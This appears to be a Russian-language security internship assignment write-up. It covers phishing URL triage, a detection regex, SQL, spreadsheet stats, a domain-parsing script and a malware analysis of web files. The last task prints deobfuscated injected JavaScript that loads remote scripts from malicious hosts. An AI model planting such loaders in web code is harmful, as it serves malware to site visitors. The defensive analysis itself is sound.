**Выполнил: Карро Вячеслав Александрович**
### Навигация
-  **[[#Задание 1]]**
- **[[#Задание 2]]**
- **[[#Задание 3]]**
- **[[#Задание 4]]**
- **[[#Задание 5]]**
- **[[#Задание 6]]**
---
# Задание 1
Перед нами 3 URL, некоторые из них, возможно, фишинговые. Проверю каждый из них по порядку. Все ссылки я открывал в браузере на виртуальной машине, предварительно отключив выполнение JavaScript.
### 1. Commerzbank
hxxps://www.kreditkartenbanking[.]de/cas/dispatch.do?bt_PRELON=1&ref=1500_COBA&service=COS&error_sto=y
Для начала загуглим Commerzbank и посмотрим его настоящий домен:
```url
https://www.commerzbank.de
```
Поскольку домены не совпадают, я решил проверить, упоминает ли Commerzbank на своем сайте URL www.kreditkartenbanking.de. 
```url
site:commerzbank.de "kreditkartenbanking.de"
```
Мне выдало ссылку, значит, на сайте есть упоминание этого URL.
![](images/safeboard_1_1.png)
Изучив сайт, нашел кнопку со ссылкой на URL 
```URL
https://kreditkartenbanking.commerzbank.de
```
Но поскольку точного совпадения пока не нашли, дальше решил пробить домен по VirusTotal:
![](images/safeboard_1_2.png)
Этот запрос пробивали последний раз 4 года назад, что вызывает подозрения.
Дальше я решил открыть ссылку на виртуальной машине. И начал изучать HTML и JavaScript код. В JavaScript коде я нашел небезопасную функцию:
```javascript
function MM_goToURL() { //v3.0
  var i, args=MM_goToURL.arguments; document.MM_returnValue = false;
  for (i=0; i<(args.length-1); i+=2) eval(args[i]+".location='"+args[i+1]+"'");
}
```
В данном фрагменте когда есть небезопасная функция eval(), которая может привести к XSS. Но данная функция не используется нигде в явном виде, к ней надо обратиться. В остальном код не вызывает подозрений. Также замечу, что сайт не адаптирован под телефон или ноутбук. Скорее всего, это URL старой страницы банка.
Дальше решил проверить отправку формы. Ввел рандомные буквы, чтобы проверить куда отправится POST запрос:
```url
https://www.kreditkartenbanking.de/cas/dispatch.do;jsessionid=<jsessionid>.tc5?ref=1500_COBA&service=COS
```
Заметим, что запрос отправляется на тот же домен, а не на домен настоящего банка. Также я заметил, что кнопка ``Passwort vergessen`` никуда не перенаправляет, хотя по логике должна. А кнопки в верхней панели и баннеры перенаправляют нас на настоящий сайт, который красиво оформлен. Я подозреваю, что это фишинговый сайт.

**Мой окончательный вердикт - True Positive.**
### 2. Banco Santander
hxxps://Santander[.]consorciei[.]com[.]br/
Для начало загуглим  Banco Santander и посмотрим его настоящее название домена.
```url
https://www.bancosantander.es/
```
Домен не совпадает, но это не означает, что это фишинговая страница. Проверим упоминания consorciei  в ``https://www.bancosantander.es/``:
```url
site:bancosantander.es "consorciei"
```
Тоже не нашлось ничего. Дальше я решил проверить URL, через VirusTotal:
![[safeboard_1_3.png]]
Дальше открыл ссылку на виртуальной машине. Перед нами страница авторизации. 
Дальше решил ввести фейковые данные, чтобы посмотреть, куда они уйдут:
```url
POST https://caas-backoffice-api-prd.consorciei.com.br/user/login
```
Дальше я проверил эту ссылку в VirusTotal:
![](images/safeboard_1_4.png)
Тут тоже все чисто, дальше я пошел проверять HTML и JavaScript код. Из интересного нашел слабую проверку отправителя SSO-сообщения:
```js
if (!e.origin.includes(window.location.origin)) return;
let { token: r } = e.data;
```
``includes()`` проверяет вхождение строки, а не точное совпадение. Чего-то связанного с фишингом на странице я не нашел. 

**Мой окончательный вердикт - False Positive.**
### 3. Госуслуги
url - hxxps://uslugi-mosreg[.]ru/
Для начало загуглим ``uslugi.mosreg`` и посмотрим, совпадает ли домен с первой попавшейся вкладкой. Первая ссылка, которую мне выдал поисковик:
```url
https://uslugi.mosreg.ru
```
URL не совпадает с тем, который система посчитала подозрительным. Это настораживает: что ссылка может быть фишинговой. Отличие настоящего URL с данной ссылкой - только в одном символе. Дальше я решил проверить сайт в VirusTotal:
![](images/safeboard_1_5.png)
Дальше я перешел по ссылке на виртуальной машине. Во-первых, у меня не спросили про cookie, обычно на подобных сайтах просят принять cookie. Дальше сама страница выглядит подозрительно. Также я заметил, что н
а сайте указаны другие данные ресурса:
```text
Контактные данные ресурса:
САЙТ: https://uslugi.mosreg.ru
E-MAIL: pgu.support@mosreg.ru
```
URL и контактные данные ресурса не сходятся, поэтому скорее всего, это фишинговый сайт. Также на сайте просрочена отметка об авторском праве:
```text
© 2025
```
На сайте нету форм для отправки своих данных. Но есть PHP код, который я нашел, при изучении того, какие вопросы отсылаются по сети.
```url
GET https://ztvzfq.com/x0jl71291/ilv/p0m03yh8q876quv786kpyub4yh.php
```
Но от него ответа нету, поэтому я не смог его изучить.
Также очень подозрительное оформление названия сайта:
![](images/safeboard_1_6.png)

**Мой окончательный вердикт - True Positive.**

---
# Задание 2
Регулярное выражение:
```
(?is)Crédit Agricole.*?<form[^>]*action=["'](\.\./)?submit\.php["'].*?<select[^>]*name=["'](region_caisse|bobiz)["']
```
`(?is)` — настройка регулярного выражения. i — не учитывать регистр, s — для поиска нужных HTML-строк, даже если они находятся на разных строках.  
`Crédit Agricole` — название банка, которое надо найти на странице.  
`.*?` — пропустить текст до следующего подходящего фрагмента, в нашем случае до `<form`.  
`<form[^>]*action=` — игнорируем все параметры, кроме `action`, не выходя за символ `>`.
`["']` — двойная или одинарная кавычка.  
`(\.\./)?` — ищет `../` или ничего.  
`submit\.php["']` — ищет текст `submit.php` и одинарную или двойную кавычку в конце.  
`.*?` — пропустить текст до следующего подходящего фрагмента, в нашем случае до `<select`.  
`<select[^>]*name=` — игнорирует все параметры, кроме `name`, не выходя за символ `>`.  
`["'](region_caisse|bobiz)["']` — одно из двух имён в одинарных или двойных кавычках.
Код для проверки:
```python
import re
from pathlib import Path

pattern = r"""(?is)Crédit Agricole.*?<form[^>]*action=["'](\.\./)?submit\.php["'].*?<select[^>]*name=["'](region_caisse|bobiz)["']"""

folder = Path("./")
spis = ["clean.html", "phish_1.html", "phish_2.html", "phish_3.html"]

for name in spis:
    html = (folder / name).read_text(encoding="utf-8")
    found = re.search(pattern, html)
    if found:
        print(name, "Фишинг")
    else:
        print(name, "Нет совпадений")
```
Вывод:
```bash
clean.html Нет совпадений
phish_1.html Фишинг
phish_2.html Фишинг
phish_3.html Фишинг
```
---
# Задание 3
```sql
SELECT DISTINCT ap_urls.id, ap_urls.url, ap_vals.value AS org_name
FROM ap_urls
JOIN ap_lbl2url ON ap_lbl2url.url_id = ap_urls.id
JOIN ap_lbl_attr_val ON ap_lbl_attr_val.id = ap_lbl2url.lav_id
JOIN ap_vals ON ap_vals.id = ap_lbl_attr_val.val_id
WHERE ap_lbl_attr_val.label_id = 4 AND ap_lbl_attr_val.attr_id = 9;
```
В данном запросе мы выбираем столбцы `ap_urls.id`, `ap_urls.url` из таблицы `ap_urls` и `ap_vals.value` из таблицы ``ap_vals``.
К каждой строке таблицы `ap_urls` присоединяем строки таблицы `ap_lbl2url`, в которых `ap_lbl2url.url_id` равен `ap_urls.id`. Дальше к каждой строке таблицы `ap_urls` присоединяем строки таблицы `ap_lbl_attr_val`, в которых `ap_lbl_attr_val.id` равен `ap_lbl2url.lav_id`. И в заключение к каждой строке таблицы `ap_urls` присоединяем строки таблицы `ap_vals`, в которых `ap_vals.id` равен `ap_lbl_attr_val.val_id`. Добавляем условие, чтобы выводились только те строки, где `ap_lbl_attr_val.label_id = 4` и `ap_lbl_attr_val.attr_id = 9`.

---
# Задание 4

- **Задание 1:** построено процентное распределение ссылок по источникам. Из 25 источников **18 дали менее 1% ссылок**. Реализовано в файле SafeBoard_4_1.xlsx
![[Pasted image 20261027002437.png|377]]
- **Задание 2:** создана сводная таблица количества ссылок за каждый день. Всего за 27 дней — **30 192 ссылки**. Реализовано в файле SafeBoard_4_2.xlsx
![[Pasted image 20261027002353.png|203]]
- **Задание 3:** построен график количества ссылок по времени суток с точностью до минуты — от **00:00 до 23:59**, суммарно за все дни. Реализовано в файле SafeBoard_4_3.xlsx
![[Pasted image 20261027002325.png|451]]

---
# Задание 5
Код скачивает список доменов, удаляет технические строки и домены, начинающиеся на `www`. Затем выделяет основной домен с учётом заданных составных суффиксов и сохраняет исходный домен и результат в `domains.xls`. Реализовано в файле SafeBoard_5.py , так же продублировал код ниже:
```python
import re
from pathlib import Path
from urllib.request import Request, urlopen
import xlwt

folder = Path("./")
input_file = folder / "domains.txt"
output_file = folder / "domains.xls"

url = "https://hell.sh/hosts/domains.txt"
request = Request(url, headers={"User-Agent": "Mozilla/5.0"})

with urlopen(request, timeout=30) as response:
    input_file.write_bytes(response.read())

print("domains.txt скачан")

suffixes = {
    "com.au", "net.au", "org.au", "edu.au", "gov.au", "asn.au", "id.au",
    "co.uk", "org.uk", "net.uk", "ac.uk", "gov.uk", "me.uk",
    "co.nz", "net.nz", "org.nz", "ac.nz", "govt.nz",
    "co.jp", "ne.jp", "or.jp", "ac.jp", "go.jp",
    "com.br", "net.br", "org.br", "com.cn", "net.cn", "org.cn",
    "co.in", "firm.in", "net.in", "org.in", "gen.in", "ind.in",
    "co.za", "org.za", "net.za", "com.tr", "com.mx", "com.sg",
    "com.hk", "com.tw", "co.kr", "co.id", "com.ua", "com.ar",
}

count = 0

book = xlwt.Workbook()
sheet_number = 1
sheet = book.add_sheet("Домены 1")

headers = ["Исходный домен", "Домен второго уровня"]
sheet.write(0, 0, headers[0])
sheet.write(0, 1, headers[1])

sheet.col(0).width = 60 * 256
sheet.col(1).width = 45 * 256

row = 1

with open(input_file, encoding="utf-8-sig") as source:
    for line in source:
        domain = line.strip()

        if not domain or domain.startswith("#"):
            continue

        name = domain.lower().rstrip(".")

        if name.startswith("www"):
            continue

        parts = name.split(".")

        if len(parts) < 2 or len(name) > 253:
            continue

        valid = True

        for part in parts:
            if not re.fullmatch(r"[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?", part):
                valid = False
                break

        if not valid:
            continue

        if not re.search(r"[a-z]", parts[-1]):
            continue

        ending = ".".join(parts[-2:])

        if ending in suffixes:
            if len(parts) < 3:
                continue

            second_level_domain = ".".join(parts[-3:])
        else:
            second_level_domain = ending

        if row == 65536:
            sheet_number += 1
            sheet = book.add_sheet("Домены " + str(sheet_number))

            sheet.write(0, 0, headers[0])
            sheet.write(0, 1, headers[1])

            sheet.col(0).width = 60 * 256
            sheet.col(1).width = 45 * 256

            row = 1

        sheet.write(row, 0, domain)
        sheet.write(row, 1, second_level_domain)

        row += 1
        count += 1

book.save(str(output_file))
print("Записано доменов:", count)
```

---

# Задание 6
Открыв архив, мы видим 2 папки. Для начала перейдём в папку `2`, посмотрим её содержимое. В первую очередь нас интересует JavaScript-код. Изучим файл `apiajax_113069.js_`. Первые четыре строки — это какие-то настройки. Дальше примерно 500 пустых строк, и в конце — обфусцированный код, что настораживает. С помощью онлайн-сервиса `https://thanhle.io.vn/de4js/` я нашёл вредоносный код:

```js
document.write('<script language="JavaScript" src="http://aptajax.info/?id=113069"></script>');
```

Браузер загружает скрипт по указанному адресу и выполняет его в контексте текущей страницы, что в сочетании с обфускацией очень **подозрительно и небезопасно**.

Теперь изучим HTML-код. Откроем файл `_index.html_` и посмотрим его содержимое.  
Заметил, что в 99-й строчке мы также видим JavaScript-код, который в открытом виде ссылается на сторонний ресурс, что **небезопасно**.

Дальше изучим содержимое второй папки. В первую очередь нас интересует JavaScript-код. Изучим файлы `adriver.core.2.js_`, `bookmark.js_` и `javascript.js_`. В первых двух файлах я не нашёл ничего интересного, а вот в последнем есть подозрительный код. В файле есть обфускация кода, и код написан в одну строку, что вызывает подозрение. Воспользовался сервисом `https://thanhle.io.vn/de4js/`, чтобы привести код в нормальное состояние и разобрать его:

```js
if (psh) {
    var d3n = "";
    var d3na = [116, 96, 110, 41, 103, 106, 110, 111, 111, 100, 98, 99, 111, 98, 100, 109, 103, 41, 109, 112];
    for (d3i = 0; d3i < d3na.length; d3i++) {
        d3n += String.fromCharCode(d3na[d3i] + 5);
    };
    var ckn = "ctd11",
        s0h = "ctd",
        d3s = "\150\164\164\160\072\057\057" + d3n + "\057" + s0h + "\057\163\143\162\151\160\164\163\056\152\163";
    var p = !1,
        q = false;
    var r = window.sidebar;
    "opera" in window && (p = c);
    r && (p = c);
    q && (p = c);
    var s = !1,
        t = navigator.platform.toLowerCase();
    0 < t.length && -1 != t.indexOf("win") && (s = c);
    var u = !1;
    if (s && p) {
        var f = (new Date((new Date).getTime() + 864E5)).toGMTString(),
            v = i();
        "0" != v && (e("1"), v = i(), "1" == v && (u = c))
    }
    u && (p && s) && function () {
        function a1() {
            if (document.body) {
                var dv = document.createElement("div");
                dv.setAttribute("id", "ieb");
                document.body.insertBefore(dv, document.body.firstChild);
                var b = document.createElement("script");
                b.setAttribute("src", d3s);
                document.body.insertBefore(b, document.body.firstChild)
            } else setTimeout(a1, 20)
        }
        a1()
    }()
}
```
В этом фрагменте кода:
- Расшифровывается адрес `hxxp://yes.losttightgirl[.]ru/ctd/scripts.js`.
- Проверяются Windows и наличие `window.opera` или `window.sidebar`.
- При выполнении условий код ждёт появления `document.body`, добавляет пустой `<div id="ieb">` и подключает внешний скрипт.
**Это подозрительный и небезопасный код.**